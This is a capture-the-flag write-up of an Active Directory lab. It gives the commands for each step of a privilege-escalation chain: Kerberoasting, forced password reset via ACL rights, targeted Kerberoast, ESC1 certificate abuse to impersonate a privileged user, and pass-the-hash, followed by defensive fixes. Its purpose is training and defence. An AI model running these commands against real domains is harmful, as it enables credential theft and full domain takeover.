# Arasaka (Easy) - Active Directory

**HackSmarter lab:** https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take

> **Chain:** foothold as `faraday` -> Kerberoast `alt.svc` -> `alt.svc` has GenericAll over `yorinobu` (force-change its password) -> `yorinobu` has GenericWrite over `soulkiller.svc` (targeted Kerberoast: write an SPN, roast, crack) -> `soulkiller.svc` can enroll in a vulnerable cert template (`AI_Takeover`, ESC1) -> request a certificate as the privileged `the_emperor` -> recover its NT hash -> Pass-the-Hash -> root flag.
> Passwords, hashes and flags rotate per deployment and are redacted.

## Kerberoast alt.svc
```
$ impacket-GetUserSPNs $DOMAIN/faraday:'<pw>' -dc-ip $DC -request        # -> alt.svc TGS
$ hashcat -m 13100 alt.tgs rockyou.txt                                   # -> <alt.svc-pw>
```

## ACL ladder: alt.svc --GenericAll--> yorinobu --GenericWrite--> soulkiller.svc
```
# GenericAll on yorinobu: force a new password
$ bloodyAD --host $DC -d $DOMAIN -u alt.svc -p '<alt.svc-pw>' set password yorinobu '<newpw>'
# GenericWrite on soulkiller.svc: targeted (write SPN) Kerberoast
$ targetedKerberoast.py -u yorinobu -p '<newpw>' -d $DOMAIN --dc-ip $DC   # -> soulkiller.svc TGS
$ hashcat -m 13100 soulkiller.tgs rockyou.txt                            # -> <soulkiller-pw>
```

## AD CS ESC1 -> the_emperor
`soulkiller.svc` can enroll in the `AI_Takeover` template (enrollee-supplies-subject + client-auth):
```
$ certipy-ad find -u soulkiller.svc@$DOMAIN -p '<soulkiller-pw>' -dc-ip $DC -vulnerable -stdout   # ESC1
$ certipy-ad req  -u soulkiller.svc@$DOMAIN -p '<soulkiller-pw>' -dc-ip $DC -target <CA-fqdn> \
    -ca <CA> -template AI_Takeover -upn the_emperor@$DOMAIN -sid <domainSID>-<rid>
$ certipy-ad auth -pfx the_emperor.pfx -dc-ip $DC               # -> the_emperor NT hash
$ nxc winrm $DC -u the_emperor -H <the_emperor-nt-hash> -x 'type C:\Users\the_emperor\Desktop\root.txt'
```

## Why it works
A pure ACL + AD CS chain: each account holds one dangerous right over the next (GenericAll ->
GenericWrite -> template enroll), and the ESC1 template lets any enrollee mint a certificate that
authenticates as an arbitrary privileged user. No password cracking is needed once you reach the ACL
edges (except the two roastable service tickets).

## Defence
- Remove GenericAll/GenericWrite held by non-tier0 accounts over other principals (audit with BloodHound).
- Strong service-account passwords / gMSA to kill Kerberoast and targeted Kerberoast.
- Fix the ESC1 template: remove enrollee-supplies-subject on client-auth templates, require manager
  approval, restrict enrollment; enforce the post-KB5014754 strong certificate mapping.
